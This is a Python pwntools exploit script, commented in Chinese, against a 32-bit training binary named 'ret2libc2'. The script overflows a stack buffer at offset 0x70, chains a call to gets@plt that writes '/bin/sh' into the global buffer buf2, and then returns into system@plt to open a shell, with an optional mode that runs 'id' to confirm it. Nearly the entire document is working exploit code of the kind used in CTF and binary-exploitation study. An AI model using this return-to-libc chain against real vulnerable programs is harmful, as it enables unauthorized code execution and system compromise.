#!/usr/bin/env python3
"""ret2libc2：二进制里没有 "/bin/sh"，先用 gets() 把 "/bin/sh" 写进可写的全局缓冲区 buf2，
再调用 system(buf2)。一次溢出里做两次函数调用。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2libc2'
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

elf = ELF(BIN, checksec=False)
gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
buf2 = elf.symbols['buf2']
print('gets@plt=%#x system@plt=%#x buf2=%#x' % (gets_plt, system_plt, buf2))

# 第一次劫持：gets(buf2)。gets 的返回地址直接写成 system@plt，
# 紧跟着的 buf2 既是 gets 的参数，也是 system 的返回地址，下一个 buf2 是 system 的参数。
payload = flat(
    b'A' * OFFSET,
    gets_plt, system_plt, buf2, buf2,
)

argv = ([RUNNER] if RUNNER else []) + [BIN]
p = process(argv)
p.recvuntil(b'What do you think ?')
p.sendline(payload)              # 覆盖返回地址
p.sendline(b'/bin/sh')           # 第二次 gets 写入 buf2 的内容
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_ret2libc2; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
